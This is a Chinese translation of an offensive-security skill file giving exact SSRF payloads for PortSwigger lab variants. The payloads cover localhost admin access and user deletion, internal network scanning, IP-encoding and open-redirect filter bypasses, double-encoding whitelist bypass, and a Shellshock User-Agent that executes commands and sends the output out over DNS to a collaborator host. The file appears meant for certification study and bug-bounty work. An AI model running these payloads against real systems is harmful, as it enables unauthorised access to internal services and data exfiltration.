---
name: SSRF — Complete Deep Dive
title: SSRF —— 完整深度剖析
description: 完整的 PortSwigger 深度剖析，附每个实验变体的精确 Payload，包括零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/ssrf/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# SSRF —— 完整深度剖析

> **深度剖析实验手册** —— 每个 PortSwigger 实验变体，附精确 Payload、
> 绕过技术与零日扩展。难度：🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- 备考 BSCP（Burp Suite Certified Practitioner）认证
- 针对这些漏洞类别测试真实目标
- 漏洞赏金狩猎 —— 这些确切技术能发现真实缺陷
- 构建漏洞利用链

## 前置条件
- Burp Suite Professional（社区版在大多数场景下够用）
- 已配置代理的浏览器
- 用于 OOB 测试的 Burp Collaborator 或 interactsh


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：利用
- 应用标准实验 Payload。
### 阶段 3：零日升级
- 模糊测试过滤器、绕过 WAF，并与其他漏洞链接。

## 实验手册

### 实验 1：针对本地服务器的基本 SSRF 🟢 学徒
```http
POST /product/stock HTTP/1.1

stockApi=http://localhost/admin
```
通过 localhost 访问管理面板，然后删除用户：`stockApi=http://localhost/admin/delete?username=carlos`
---

### 实验 2：针对另一个后端 🟢 学徒
```http
stockApi=http://192.168.0.§1§:8080/admin
```
Burp Intruder：扫描 `192.168.0.1-255` 的 8080 端口以寻找内部管理界面。
---

### 实验 3：带外盲测 🟡 从业者
```http
Referer: http://BURP-COLLAB.net
```
某些应用会在服务器端从 Referer URL 获取分析数据。
---

### 实验 4：基于黑名单的过滤器绕过 🟡 从业者
```http
stockApi=http://127.1/Admin
# 绕过：127.1（简写）、Admin（大小写变体）
# 也可尝试：http://2130706433（十进制 IP）、http://017700000001（八进制）
```
---

### 实验 5：通过开放重定向绕过过滤器 🟡 从业者
```http
stockApi=/product/nextProduct?currentProductId=1%26path=http://192.168.0.12:8080/admin
```
SSRF 过滤器检查 stockApi 的域名。同域上的开放重定向会获取内部 URL。
---

### 实验 6：结合 Shellshock 的盲 SSRF 🔴 专家
```http
Referer: http://192.168.0.§1§:8080
User-Agent: () { :; }; /usr/bin/nslookup $(whoami).COLLAB.net
```
盲 SSRF + 内部服务器上的 Shellshock。扫描内部网段，通过 DNS 外泄数据。
---

### 实验 7：基于白名单的过滤器 🔴 专家
```http
stockApi=http://localhost%2523@stock.weliketoshop.net/admin
# URL：localhost#@stock.weliketoshop.net → 浏览器看到 stock...，服务器看到 localhost
# 双重 URL 编码：%23 -> %2523
```


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入校验与参数化查询。
- 创建 WAF 规则以遮蔽通用攻击模式。

## 零日研究方法论
当标准技术不奏效时：
1. **识别过滤器**：哪些字符/模式被拦截？
2. **研究绕过**：在 GitHub、Twitter、PortSwigger Research 上搜索新技术
3. **大量模糊测试**：使用 Burp Intruder 配合自定义字符集/标签列表
4. **链接漏洞**：把两个中危发现组合成一个严重问题
5. **检查编码层**：URL、HTML 实体、Unicode、双重编码、XML 实体


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger Vectors | 针对漏洞类别的标准化方法。 |
| Payload Encoding | 修改 Payload 以绕过基础字符串匹配 WAF。 |


## 输出格式
```
漏洞深度剖析报告
==============================
目标向量：[端点]
绕过技术：[绕过说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入校验：** 净化并对所有输入做严格类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [PortSwigger All Labs](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/ssrf/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
